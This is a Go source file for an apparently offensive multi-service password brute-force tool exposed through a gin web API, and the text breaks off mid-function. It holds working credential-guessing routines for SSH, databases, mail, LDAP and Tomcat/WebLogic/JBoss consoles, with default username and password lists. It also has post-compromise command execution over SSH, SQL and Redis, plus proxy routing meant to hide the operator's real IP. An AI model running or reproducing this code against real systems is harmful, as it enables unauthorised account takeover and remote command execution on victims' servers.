package api

import (
	"bufio"
	"context"
	"crypto/des"
	"crypto/tls"
	"database/sql"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/smtp"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/go-ldap/ldap/v3"
	"github.com/go-redis/redis/v8"
	"github.com/jlaffaye/ftp"
	"go.mongodb.org/mongo-driver/bson"
	"go.mongodb.org/mongo-driver/mongo"
	"go.mongodb.org/mongo-driver/mongo/options"
	"golang.org/x/crypto/ssh"

	// SQL 驱动注册（blank import，触发 init 注册）
	_ "github.com/go-sql-driver/mysql"
	_ "github.com/lib/pq"
	_ "github.com/microsoft/go-mssqldb"
	smb2 "github.com/projectdiscovery/go-smb2"
	_ "github.com/sijms/go-ora/v2"
	"yokantest2/internal/utils"
)

// BruteForceHandler 密码爆破处理器
type BruteForceHandler struct {
	tasks sync.Map // task_id -> *BruteForceTask
}

// NewBruteForceHandler 创建密码爆破处理器
func NewBruteForceHandler() *BruteForceHandler {
	return &BruteForceHandler{}
}

// ServiceStats 单个服务的爆破进度
type ServiceStats struct {
	Total int `json:"total"` // 该服务需处理的目标总数
	Done  int `json:"done"`  // 已完成（无论存活与否）
	Alive int `json:"alive"` // 存活目标数
	Crack int `json:"crack"` // 成功破解数
}

// BruteForceTask 爆破任务
type BruteForceTask struct {
	ID              string                   `json:"id"`
	Targets         []string                 `json:"targets"`
	Services        []string                 `json:"services"`
	Status          string                   `json:"status"` // running, completed, failed, stopped
	StartTime       time.Time                `json:"start_time"`
	EndTime         *time.Time               `json:"end_time,omitempty"`
	Results         []BruteForceResult       `json:"results"`
	Output          string                   `json:"output"`
	Error           string                   `json:"error,omitempty"`
	TotalAlive      int                      `json:"total_alive"`
	TotalCrack      int                      `json:"total_crack"`
	TotalQueue      int                      `json:"total_queue"`
	DoneQueue       int                      `json:"done_queue"`
	ServiceProgress map[string]*ServiceStats `json:"service_progress"` // 每个服务的独立进度
	mu              sync.Mutex
	cancel          chan struct{}
	cancelOnce      sync.Once
	aliveHosts      map[string]bool // 已确认存活的 host:port，用于去重计数
}

// BruteForceResult 爆破结果条目
type BruteForceResult struct {
	ID       int    `json:"id"`
	IP       string `json:"ip"`
	Port     int    `json:"port"`
	Service  string `json:"service"`
	Username string `json:"username"`
	Password string `json:"password"`
	Banner   string `json:"banner"`
	CmdExec  string `json:"cmd_exec"`
	Success  bool   `json:"success"`
	Time     string `json:"time"`
}

// TargetServicePair 目标-服务精确配对（避免交叉乘积）
type TargetServicePair struct {
	Target  string // IP:port
	Service string // 服务名（小写）
}

// BruteForceRequest 爆破请求
type BruteForceRequest struct {
	Targets       []string            `json:"targets" binding:"required"`  // 支持多目标
	Services      []string            `json:"services" binding:"required"` // 支持多服务
	Pairs         []TargetServicePair `json:"-"`                           // 精确配对（优先于 Targets×Services 交叉乘积）
	Usernames     []string            `json:"usernames"`
	Passwords     []string            `json:"passwords"`
	UserFile      string              `json:"user_file"`
	PassFile      string              `json:"pass_file"`
	Threads       int                 `json:"threads"`
	Timeout       int                 `json:"timeout"`
	OnlyOne       bool                `json:"only_one"`       // 仅破解一个账户
	CmdExec       string              `json:"cmd_exec"`       // 成功后执行命令
	CustomPorts   map[string]int      `json:"custom_ports"`   // 自定义服务端口，key=服务名(小写)
	OracleService string              `json:"oracle_service"` // Oracle service_name（必填，否则无法连接）
}

// defaultServicePorts 各服务的默认端口（用于目标未携带端口时的回落）
var defaultServicePorts = map[string]int{
	"ssh": 22, "ftp": 21, "telnet": 23,
	"rdp": 3389, "smb": 445, "vnc": 5900, "winrm": 5985, "svn": 3690,
	"mysql": 3306, "mssql": 1433, "sqlserver": 1433,
	"oracle":     1521,
	"postgresql": 5432, "postgres": 5432, "mongodb": 27017,
	"redis": 6379, "memcached": 11211, "elasticsearch": 9200,
	"dmsql":  5236,
	"tomcat": 8080, "weblogic": 7001, "jboss": 8081,
	"zookeeper": 2181, "activemq": 61613, "kafka": 9092, "rabbitmq": 5672,
	"ldap": 389, "ldaps": 636, "rsync": 873, "snmp": 161,
	"docker": 2375, "neo4j": 7474,
	"mqtt": 1883, "rtsp": 554, "socks5": 1080,
	"smtp": 25, "pop3": 110, "imap": 143,
	"smtp_ssl": 465, "imap_ssl": 993, "pop3_ssl": 995,
	"webdav": 80, "routeros": 8291,
}

// CrackDict 目录路径（相对于工作目录）
const crackDictDir = "CrackDict"

// serviceCrackName 服务名（小写）→ CrackDict 文件名前缀（{Name}-user.txt / {Name}-pass.txt）
var serviceCrackName = map[string]string{
	"ssh": "SSH", "rdp": "RDP", "smb": "SMB",
	"mysql": "MYSQL", "sqlserver": "SQLServer",
	"mongodb": "MongoDB", "redis": "Redis", "postgresql": "PostgreSQL",
	"postgres": "PostgreSQL", "oracle": "Oracle", "dmsql": "DMSQL", "memcached": "MemCached",
	"elasticsearch": "Elasticsearch", "ftp": "FTP", "telnet": "Telnet",
	"winrm": "WinRM", "vnc": "VNC", "svn": "SVN",
	"tomcat": "Tomcat", "weblogic": "WebLogic", "jboss": "Jboss",
	"zookeeper": "Zookeeper", "activemq": "ActiveMQ", "kafka": "Kafka",
	"rabbitmq": "RabbitMQ",
	"ldap":     "LDAP", "ldaps": "LDAPS", "rsync": "Rsync", "snmp": "SNMP",
	"mssql":  "SQLServer",
	"docker": "Docker", "neo4j": "Neo4j",
	"mqtt": "MQTT", "rtsp": "RTSP", "socks5": "Socks5",
	"smtp": "SMTP", "pop3": "POP3", "imap": "IMAP",
	"smtp_ssl": "SMTP_SSL", "imap_ssl": "IMAP_SSL", "pop3_ssl": "POP3_SSL",
	"webdav": "Webdav", "routeros": "RouterOS",
}

// crackDictPath 返回某服务的字典文件路径，dictType = "user" | "pass"
func crackDictPath(service, dictType string) string {
	name, ok := serviceCrackName[strings.ToLower(service)]
	if !ok {
		return ""
	}
	return fmt.Sprintf("%s/%s-%s.txt", crackDictDir, name, dictType)
}

// runBatchBrute 执行批量爆破
func (h *BruteForceHandler) runBatchBrute(task *BruteForceTask, req BruteForceRequest) {
	workers := make(chan struct{}, req.Threads)
	var wg sync.WaitGroup

	// 构建待执行的 (target, service) 列表
	// 优先使用精确配对（来自 port_scan_result），避免交叉乘积导致大量无效尝试
	type pair struct{ target, service string }
	var pairs []pair
	if len(req.Pairs) > 0 {
		for _, p := range req.Pairs {
			pairs = append(pairs, pair{p.Target, p.Service})
		}
	} else {
		for _, target := range task.Targets {
			for _, service := range task.Services {
				pairs = append(pairs, pair{target, service})
			}
		}
	}

outer:
	for _, p := range pairs {
		select {
		case <-task.cancel:
			break outer
		default:
		}

		wg.Add(1)
		go func(t, s string) {
			defer wg.Done()
			defer func() {
				if r := recover(); r != nil {
					fmt.Printf("⚠️ [密码爆破] goroutine panic recovered: target=%s service=%s err=%v\n", t, s, r)
				}
			}()
			workers <- struct{}{}
			defer func() { <-workers }()

			result := h.bruteSingleTarget(task, t, s, req)

			task.mu.Lock()
			task.DoneQueue++
			if sp, ok := task.ServiceProgress[strings.ToLower(s)]; ok {
				if result != nil {
					sp.Crack++
				}
			}
			if result != nil {
				task.Results = append(task.Results, *result)
				task.TotalCrack++
			}
			task.mu.Unlock()

			// OnlyOne：用 sync.Once 保证 close 只调用一次
			if req.OnlyOne && result != nil {
				task.cancelOnce.Do(func() { close(task.cancel) })
			}
		}(p.target, p.service)
	}

	wg.Wait()

	task.mu.Lock()
	if task.Status == "running" {
		task.Status = "completed"
	}
	endTime := time.Now()
	task.EndTime = &endTime
	task.mu.Unlock()
}

// bruteSingleTarget 爆破单个目标
func (h *BruteForceHandler) bruteSingleTarget(task *BruteForceTask, target, service string, req BruteForceRequest) *BruteForceResult {
	host, port := parseTarget(target)
	if host == "" {
		return nil
	}
	// 补全端口：自定义端口 → 默认端口
	if port == 0 {
		if req.CustomPorts != nil {
			if cp, ok := req.CustomPorts[service]; ok && cp > 0 {
				port = cp
			}
		}
		if port == 0 {
			if dp, ok := defaultServicePorts[service]; ok {
				port = dp
			}
		}
		if port == 0 {
			return nil
		}
	}

	proxyDecision, proxyErr := utils.ResolveManagedProxyDecision(utils.LoadProxyConfig(), utils.ProxyClassTargetProbe, false)
	proxyRequired := proxyErr != nil || proxyDecision.UseProxy
	if proxyRequired && !bruteForceServiceUsesManagedHTTP(service) {
		fmt.Printf("⚠️ [密码爆破] %s %s:%d 不支持通过当前HTTP代理池进行协议级探测，已阻止直连以避免暴露真实IP\n", service, host, port)
		return nil
	}

	addr := net.JoinHostPort(host, strconv.Itoa(port))
	if !proxyRequired {
		// TCP 存活检测（3s 超时）。全局代理池启用时不能直连探活；
		// 支持 HTTP 代理的服务会直接进入托管 HTTP 客户端探测。
		conn, err := net.DialTimeout("tcp", addr, 3*time.Second)
		if err != nil {
			return nil // 端口不通，跳过
		}
		conn.Close()
	}

	// 记录存活主机（全局去重计数 + 服务维度计数）
	aliveKey := addr
	task.mu.Lock()
	if !task.aliveHosts[aliveKey] {
		task.aliveHosts[aliveKey] = true
		task.TotalAlive++
	}
	if sp, ok := task.ServiceProgress[strings.ToLower(service)]; ok {
		sp.Alive++
	}
	task.mu.Unlock()

	// 根据服务选择爆破函数
	var bruteFunc func(string, int, string, string) bool
	switch strings.ToLower(service) {
	case "ssh":
		bruteFunc = bruteSSH
	case "ftp":
		bruteFunc = bruteFTP
	case "mysql":
		bruteFunc = bruteMySQL
	case "mssql", "sqlserver":
		bruteFunc = bruteMSSQL
	case "redis":
		bruteFunc = bruteRedis
	case "mongodb":
		bruteFunc = bruteMongoDB
	case "postgresql", "postgres":
		bruteFunc = brutePostgreSQL
	case "dmsql":
		bruteFunc = bruteDMSQL
	case "oracle":
		svcName := req.OracleService
		if svcName == "" {
			svcName = "orcl"
		}
		bruteFunc = func(h string, p int, u, pw string) bool {
			return bruteOracle(h, p, u, pw, svcName)
		}
	case "rdp":
		bruteFunc = bruteRDP
	case "smb":
		bruteFunc = bruteSMB
	case "vnc":
		bruteFunc = bruteVNC
	case "telnet":
		bruteFunc = bruteTelnet
	case "ldap":
		bruteFunc = bruteLDAP
	case "ldaps":
		bruteFunc = bruteLDAPS
	case "memcached":
		bruteFunc = bruteMemcached
	case "elasticsearch":
		bruteFunc = bruteElasticsearch
	case "winrm":
		bruteFunc = bruteWinRM
	case "svn":
		bruteFunc = bruteSVN
	case "zookeeper":
		bruteFunc = bruteZookeeper
	case "activemq":
		bruteFunc = bruteActiveMQ
	case "kafka":
		bruteFunc = bruteKafka
	case "rabbitmq":
		bruteFunc = bruteRabbitMQ
	case "rsync":
		bruteFunc = bruteRsync
	case "snmp":
		bruteFunc = bruteSNMP
	case "docker":
		bruteFunc = bruteDocker
	case "neo4j":
		bruteFunc = bruteNeo4j
	case "mqtt":
		bruteFunc = bruteMQTT
	case "rtsp":
		bruteFunc = bruteRTSP
	case "socks5":
		bruteFunc = bruteSocks5
	case "smtp":
		bruteFunc = bruteSMTP
	case "pop3":
		bruteFunc = brutePOP3
	case "imap":
		bruteFunc = bruteIMAP
	case "smtp_ssl":
		bruteFunc = bruteSMTPSSL
	case "imap_ssl":
		bruteFunc = bruteIMAPSSL
	case "pop3_ssl":
		bruteFunc = brutePOP3SSL
	case "webdav":
		bruteFunc = bruteWebDAV
	case "routeros":
		bruteFunc = bruteRouterOS
	case "tomcat":
		bruteFunc = bruteTomcat
	case "weblogic":
		bruteFunc = bruteWebLogic
	case "jboss":
		bruteFunc = bruteJBoss
	default:
		// 其他服务暂未实现，仅记录存活，不爆破
		return nil
	}

	// 加载字典
	usernames := loadUsernames(service, req.UserFile, req.Usernames)
	passwords := loadPasswords(service, req.PassFile, req.Passwords)

	result := &BruteForceResult{
		IP:      host,
		Port:    port,
		Service: service,
		Time:    time.Now().Format("15:04:05"),
	}

	svcKey := strings.ToLower(service)
	// 遍历用户名×密码，每次尝试递增进度
	for _, username := range usernames {
		for _, password := range passwords {
			// 检查是否已取消
			select {
			case <-task.cancel:
				return nil
			default:
			}
			var ok bool
			func() {
				defer func() {
					if r := recover(); r != nil {
						fmt.Printf("⚠️ [密码爆破] bruteFunc panic: %s %s:%d user=%s err=%v\n", service, host, port, username, r)
					}
				}()
				ok = bruteFunc(host, port, username, password)
			}()
			task.mu.Lock()
			if sp, exists := task.ServiceProgress[svcKey]; exists {
				sp.Done++
			}
			task.mu.Unlock()
			if ok {
				result.Success = true
				result.Username = username
				result.Password = password
				if !proxyRequired {
					result.Banner = getBanner(host, port, service) // 仅在不会违反代理策略时获取Banner
				}
				if req.CmdExec != "" && !proxyRequired {
					result.CmdExec = execCommand(host, port, service, username, password, req.CmdExec)
				}
				return result
			}
		}
	}

	return nil
}

func bruteForceServiceUsesManagedHTTP(service string) bool {
	switch strings.ToLower(service) {
	case "elasticsearch", "winrm", "docker", "neo4j", "webdav", "routeros", "tomcat", "weblogic", "jboss":
		return true
	default:
		return false
	}
}

// parseTarget 解析目标字符串，返回主机和端口
// 支持 "host:port" 和纯 "host" 两种格式，纯host时port返回0
func parseTarget(target string) (string, int) {
	target = strings.TrimSpace(target)
	if idx := strings.LastIndex(target, ":"); idx != -1 {
		portStr := target[idx+1:]
		port, err := strconv.Atoi(portStr)
		if err == nil && port > 0 && port <= 65535 {
			return target[:idx], port
		}
	}
	// 无端口，返回host本身，port=0由调用方按服务补全
	if target != "" {
		return target, 0
	}
	return "", 0
}

// loadUsernames 加载用户名字典（优先级：自定义列表 > 指定文件 > CrackDict > 硬编码兜底）
func loadUsernames(service, userFile string, customUsers []string) []string {
	if len(customUsers) > 0 {
		return customUsers
	}
	if userFile != "" {
		if users, err := readLines(userFile); err == nil {
			return users
		}
	}
	if p := crackDictPath(service, "user"); p != "" {
		if users, err := readLines(p); err == nil && len(users) > 0 {
			return users
		}
	}
	// 兜底
	fallback := map[string][]string{
		"ssh": {"root", "admin"}, "ftp": {"anonymous", "admin"},
		"mysql": {"root"}, "mssql": {"sa"}, "redis": {""}, "mongodb": {"admin"},
	}
	if v, ok := fallback[strings.ToLower(service)]; ok {
		return v
	}
	return []string{"admin", "root"}
}

// loadPasswords 加载密码字典（优先级：自定义列表 > 指定文件 > CrackDict > 硬编码兜底）
func loadPasswords(service, passFile string, customPass []string) []string {
	if len(customPass) > 0 {
		return customPass
	}
	if passFile != "" {
		if pass, err := readLines(passFile); err == nil {
			return pass
		}
	}
	if p := crackDictPath(service, "pass"); p != "" {
		if pass, err := readLines(p); err == nil && len(pass) > 0 {
			return pass
		}
	}
	// 兜底
	return []string{"", "123456", "password", "admin", "root"}
}

// readLines 读取文件内容按行返回
func readLines(filename string) ([]string, error) {
	content, err := os.ReadFile(filename)
	if err != nil {
		return nil, err
	}

	lines := strings.Split(string(content), "\n")
	var result []string

	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "#") {
			result = append(result, line)
		}
	}

	return result, nil
}

// getBanner 获取服务 Banner（仅返回可打印的人类可读字符串）
func getBanner(host string, port int, service string) string {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 2*time.Second)
	if err != nil {
		return ""
	}
	defer conn.Close()
	conn.SetReadDeadline(time.Now().Add(2 * time.Second))

	buf := make([]byte, 2048)

	switch strings.ToLower(service) {
	case "ssh":
		n, _ := conn.Read(buf)
		return strings.TrimRight(string(buf[:n]), "\r\n ")

	case "ftp":
		n, _ := conn.Read(buf)
		return strings.TrimRight(string(buf[:n]), "\r\n ")

	case "smtp":
		n, _ := conn.Read(buf)
		return strings.TrimRight(string(buf[:n]), "\r\n ")

	case "pop3":
		n, _ := conn.Read(buf)
		return strings.TrimRight(string(buf[:n]), "\r\n ")

	case "imap":
		n, _ := conn.Read(buf)
		return strings.TrimRight(string(buf[:n]), "\r\n ")

	case "mysql":
		// MySQL 握手包：4 字节报头 + 1 字节协议版本 + null 结尾的版本字符串
		n, _ := conn.Read(buf)
		if n > 5 {
			data := buf[5:n]
			for i, b := range data {
				if b == 0 {
					return "MySQL " + string(data[:i])
				}
			}
		}
		return ""

	case "redis":
		conn.Write([]byte("INFO server\r\n"))
		n, _ := conn.Read(buf)
		for _, line := range strings.Split(string(buf[:n]), "\n") {
			line = strings.TrimRight(line, "\r")
			if strings.HasPrefix(line, "redis_version:") || strings.HasPrefix(line, "redis_mode:") || strings.HasPrefix(line, "os:") {
				return line
			}
		}
		return ""

	case "telnet":
		// 过滤 IAC 协商字节，只保留可打印 ASCII
		time.Sleep(300 * time.Millisecond)
		n, _ := conn.Read(buf)
		var clean []byte
		for i := 0; i < n; i++ {
			b := buf[i]
			if b == 0xFF && i+2 < n { // IAC
				i += 2
			} else if b >= 32 && b < 127 {
				clean = append(clean, b)
			}
		}
		return strings.TrimSpace(string(clean))

	case "tomcat", "weblogic", "jboss":
		conn.Write([]byte("GET / HTTP/1.0\r\nHost: " + host + "\r\n\r\n"))
		n, _ := conn.Read(buf)
		resp := string(buf[:n])
		var parts []string
		for _, line := range strings.Split(resp, "\n") {
			line = strings.TrimRight(line, "\r")
			lower := strings.ToLower(line)
			if strings.HasPrefix(line, "HTTP/") || strings.HasPrefix(lower, "server:") || strings.HasPrefix(lower, "x-powered-by:") {
				parts = append(parts, line)
			}
		}
		return strings.Join(parts, " | ")
	}

	return ""
}

// bruteSSH SSH爆破
func bruteSSH(host string, port int, username, password string) bool {
	config := &ssh.ClientConfig{
		User: username,
		Auth: []ssh.AuthMethod{
			ssh.Password(password),
		},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         3 * time.Second,
	}

	client, err := ssh.Dial("tcp", fmt.Sprintf("%s:%d", host, port), config)
	if err != nil {
		return false
	}
	defer client.Close()

	return true
}

// bruteFTP FTP爆破
func bruteFTP(host string, port int, username, password string) bool {
	// 连接FTP服务器
	c, err := ftp.Dial(fmt.Sprintf("%s:%d", host, port), ftp.DialWithTimeout(3*time.Second))
	if err != nil {
		return false
	}
	defer c.Quit()

	// 登录
	if err := c.Login(username, password); err != nil {
		return false
	}

	return true
}

// bruteMySQL MySQL爆破
func bruteMySQL(host string, port int, username, password string) bool {
	dsn := fmt.Sprintf("%s:%s@tcp(%s:%d)/?timeout=3s&readTimeout=3s&writeTimeout=3s", username, password, host, port)
	db, err := sql.Open("mysql", dsn)
	if err != nil {
		return false
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	return db.PingContext(ctx) == nil
}

// bruteMSSQL MSSQL爆破
func bruteMSSQL(host string, port int, username, password string) bool {
	connStr := fmt.Sprintf("server=%s;user id=%s;password=%s;port=%d;connect timeout=3",
		host, username, password, port)
	db, err := sql.Open("mssql", connStr)
	if err != nil {
		return false
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	return db.PingContext(ctx) == nil
}

// bruteRedis Redis爆破
func bruteRedis(host string, port int, username, password string) bool {
	// Redis 6.0之前版本只支持密码认证
	opt := &redis.Options{
		Addr:        fmt.Sprintf("%s:%d", host, port),
		Username:    username,
		Password:    password,
		DB:          0,
		DialTimeout: 3 * time.Second,
	}

	client := redis.NewClient(opt)
	defer client.Close()

	// 尝试执行PING命令
	_, err := client.Ping(context.Background()).Result()
	return err == nil
}

// bruteMongoDB MongoDB爆破，优先按默认 authSource，再回退 admin，覆盖 CrackDict 常见账号。
func bruteMongoDB(host string, port int, username, password string) bool {
	for _, authSource := range []string{"", "admin"} {
		uri := fmt.Sprintf("mongodb://%s:%s@%s:%d/?connectTimeoutMS=3000", username, password, host, port)
		if authSource != "" {
			uri = fmt.Sprintf("mongodb://%s:%s@%s:%d/?authSource=%s&connectTimeoutMS=3000", username, password, host, port, authSource)
		}
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		client, err := mongo.Connect(ctx, options.Client().ApplyURI(uri))
		if err == nil {
			_, err = client.ListDatabaseNames(ctx, bson.D{})
			_ = client.Disconnect(ctx)
		}
		cancel()
		if err == nil {
			return true
		}
	}
	return false
}

// execCommand 执行命令
func execCommand(host string, port int, service, username, password, cmd string) string {
	switch strings.ToLower(service) {
	case "ssh":
		return execSSHCommand(host, port, username, password, cmd)
	case "mysql":
		return execMySQLCommand(host, port, username, password, cmd)
	case "redis":
		return execRedisCommand(host, port, password, cmd)
	case "mssql", "sqlserver":
		return execMSSQLCommand(host, port, username, password, cmd)
	case "postgresql", "postgres":
		return execPostgreSQLCommand(host, port, username, password, cmd)
	case "dmsql":
		return execDMSQLCommand(host, port, username, password, cmd)
	}
	return ""
}

// isSQLCommand 判断字符串是否是 SQL 语句（非 shell 命令）
func isSQLCommand(cmd string) bool {
	upper := strings.ToUpper(strings.TrimSpace(cmd))
	sqlKeywords := []string{"SELECT", "INSERT", "UPDATE", "DELETE", "WITH", "SHOW", "EXEC", "EXECUTE", "CALL", "EXPLAIN", "GRANT", "CREATE", "DROP", "ALTER", "USE", "SET"}
	for _, kw := range sqlKeywords {
		if strings.HasPrefix(upper, kw) {
			return true
		}
	}
	return false
}

// execMSSQLCommand 通过 MSSQL 执行 SQL（cmd 为 SQL 语句，默认 SELECT @@version）
func execMSSQLCommand(host string, port int, username, password, cmd string) string {
	if cmd == "" || !isSQLCommand(cmd) {
		cmd = "SELECT @@version"
	}
	dsn := fmt.Sprintf("sqlserver://%s:%s@%s:%d?dial+timeout=5&connection+timeout=5", username, password, host, port)
	db, err := sql.Open("sqlserver", dsn)
	if err != nil {
		return ""
	}
	defer db.Close()
	return execSQLRows(db, cmd)
}

// execPostgreSQLCommand 通过 PostgreSQL 执行 SQL
func execPostgreSQLCommand(host string, port int, username, password, cmd string) string {
	if cmd == "" || !isSQLCommand(cmd) {
		cmd = "SELECT current_user || '@' || current_database() || ' | ' || version()"
	}
	dsn := fmt.Sprintf("host=%s port=%d user=%s password=%s dbname=postgres sslmode=disable connect_timeout=5",
		host, port, username, password)
	db, err := sql.Open("postgres", dsn)
	if err != nil {
		return ""
	}
	defer db.Close()
	return execSQLRows(db, cmd)
}

// execSQLRows 通用 SQL 查询并返回文本结果
func execSQLRows(db *sql.DB, query string) string {
	rows, err := db.Query(query)
	if err != nil {
		return err.Error()
	}
	defer rows.Close()

	cols, err := rows.Columns()
	if err != nil {
		return ""
	}
	values := make([]interface{}, len(cols))
	ptrs := make([]interface{}, len(cols))
	for i := range values {
		ptrs[i] = &values[i]
	}

	var result strings.Builder
	for rows.Next() {
		if err := rows.Scan(ptrs...); err != nil {
			continue
		}
		for _, v := range values {
			if v != nil {
				result.WriteString(fmt.Sprintf("%v\t", v))
			}
		}
		result.WriteString("\n")
	}
	return strings.TrimRight(result.String(), "\t\n")
}

// execSSHCommand 通过SSH执行命令
func execSSHCommand(host string, port int, username, password, cmd string) string {
	config := &ssh.ClientConfig{
		User: username,
		Auth: []ssh.AuthMethod{
			ssh.Password(password),
		},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}

	client, err := ssh.Dial("tcp", fmt.Sprintf("%s:%d", host, port), config)
	if err != nil {
		return ""
	}
	defer client.Close()

	session, err := client.NewSession()
	if err != nil {
		return ""
	}
	defer session.Close()

	output, err := session.CombinedOutput(cmd)
	if err != nil {
		return ""
	}

	return string(output)
}

// execMySQLCommand 通过MySQL执行命令
func execMySQLCommand(host string, port int, username, password, cmd string) string {
	dsn := fmt.Sprintf("%s:%s@tcp(%s:%d)/?timeout=5s", username, password, host, port)
	db, err := sql.Open("mysql", dsn)
	if err != nil {
		return ""
	}
	defer db.Close()

	rows, err := db.Query(cmd)
	if err != nil {
		return ""
	}
	defer rows.Close()

	var result strings.Builder
	columns, err := rows.Columns()
	if err != nil {
		return ""
	}

	values := make([]interface{}, len(columns))
	valuePtrs := make([]interface{}, len(columns))
	for i := range values {
		valuePtrs[i] = &values[i]
	}

	for rows.Next() {
		err := rows.Scan(valuePtrs...)
		if err != nil {
			continue
		}

		for _, col := range values {
			if col != nil {
				result.WriteString(fmt.Sprintf("%v\t", col))
			}
		}
		result.WriteString("\n")
	}

	return result.String()
}

// execRedisCommand 通过Redis执行命令
func execRedisCommand(host string, port int, password, cmd string) string {
	opt := &redis.Options{
		Addr:        fmt.Sprintf("%s:%d", host, port),
		Password:    password,
		DB:          0,
		DialTimeout: 3 * time.Second,
	}

	client := redis.NewClient(opt)
	defer client.Close()

	args := strings.Fields(cmd)
	if len(args) == 0 {
		return ""
	}

	cmdName := args[0]
	cmdArgs := args[1:]

	result, err := client.Do(context.Background(), append([]interface{}{cmdName}, sliceToInterface(cmdArgs)...)...).Result()
	if err != nil {
		return ""
	}

	return fmt.Sprintf("%v", result)
}

// sliceToInterface 将字符串切片转换为空接口切片
func sliceToInterface(s []string) []interface{} {
	result := make([]interface{}, len(s))
	for i, v := range s {
		result[i] = v
	}
	return result
}

// brutePostgreSQL PostgreSQL爆破（lib/pq 驱动）
func brutePostgreSQL(host string, port int, username, password string) bool {
	dsn := fmt.Sprintf("host=%s port=%d user=%s password=%s dbname=postgres sslmode=disable connect_timeout=3",
		host, port, username, password)
	db, err := sql.Open("postgres", dsn)
	if err != nil {
		return false
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	return db.PingContext(ctx) == nil
}

// bruteTelnet Telnet爆破（raw TCP 发送 user/pass 检查响应特征）
func bruteTelnet(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(6 * time.Second))

	buf := make([]byte, 4096)
	// 读取初始 banner / IAC 协商
	conn.Read(buf)

	// 发送用户名
	conn.Write([]byte(username + "\r\n"))
	time.Sleep(300 * time.Millisecond)
	conn.Read(buf)

	// 发送密码
	conn.Write([]byte(password + "\r\n"))
	time.Sleep(500 * time.Millisecond)
	n, _ := conn.Read(buf)
	resp := strings.ToLower(string(buf[:n]))

	// 成功特征：shell prompt 或 last login 提示
	return strings.ContainsAny(resp, "$#>") ||
		strings.Contains(resp, "last login") ||
		strings.Contains(resp, "welcome")
}

// bruteSMTP SMTP AUTH LOGIN/PLAIN 爆破
func bruteSMTP(host string, port int, username, password string) bool {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, 3*time.Second)
	if err != nil {
		return false
	}
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	client, err := smtp.NewClient(conn, host)
	if err != nil {
		conn.Close()
		return false
	}
	defer client.Close()
	auth := smtp.PlainAuth("", username, password, host)
	return client.Auth(auth) == nil
}

// brutePOP3 POP3 明文爆破
func brutePOP3(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	reader := bufio.NewReader(conn)
	reader.ReadString('\n')
	fmt.Fprintf(conn, "USER %s\r\n", username)
	reader.ReadString('\n')
	fmt.Fprintf(conn, "PASS %s\r\n", password)
	line, _ := reader.ReadString('\n')
	return strings.HasPrefix(line, "+OK")
}

// bruteIMAP IMAP 明文爆破
func bruteIMAP(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	reader := bufio.NewReader(conn)
	reader.ReadString('\n')
	fmt.Fprintf(conn, "a1 LOGIN %s %s\r\n", username, password)
	line, _ := reader.ReadString('\n')
	return strings.Contains(line, "a1 OK")
}

// bruteLDAP LDAP Simple Bind 爆破
func bruteLDAP(host string, port int, username, password string) bool {
	conn, err := ldap.DialURL(fmt.Sprintf("ldap://%s:%d", host, port),
		ldap.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second}))
	if err != nil {
		return false
	}
	defer conn.Close()
	return conn.Bind(username, password) == nil
}

func newBruteForceTargetHTTPClient(timeout time.Duration, noRedirect bool) *http.Client {
	client, err := utils.CreateManagedHTTPClient(timeout, utils.ManagedTransportOptions{
		TrafficClass: utils.ProxyClassTargetProbe,
	})
	if err != nil {
		client = utils.NewFailingHTTPClient(timeout, fmt.Errorf("爆破HTTP探测代理配置无效: %w", err))
	}
	if noRedirect {
		client.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}
	}
	return client
}

// bruteHTTPBasicAuth HTTP Basic Auth 通用函数
func bruteHTTPBasicAuth(host string, port int, username, password, path string) bool {
	url := fmt.Sprintf("http://%s:%d%s", host, port, path)
	client := newBruteForceTargetHTTPClient(3*time.Second, true)
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return false
	}
	req.SetBasicAuth(username, password)
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode == http.StatusOK || resp.StatusCode == http.StatusFound
}

// bruteTomcat Tomcat Manager HTTP Basic Auth
func bruteTomcat(host string, port int, username, password string) bool {
	return bruteHTTPBasicAuth(host, port, username, password, "/manager/html")
}

// bruteWebLogic WebLogic Console HTTP Basic Auth
func bruteWebLogic(host string, port int, username, password string) bool {
	return bruteHTTPBasicAuth(host, port, username, password, "/console")
}

// bruteJBoss JBoss JMX Console HTTP Basic Auth
func bruteJBoss(host string, port int, username, password string) bool {
	return bruteHTTPBasicAuth(host, port, username, password, "/jmx-console/")
}

// HTTP 处理方法

// StartBruteForce 开始爆破任务
func (h *BruteForceHandler) StartBruteForce(c *gin.Context) {
	var req BruteForceRequest
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(400, gin.H{"error": err.Error()})
		return
	}
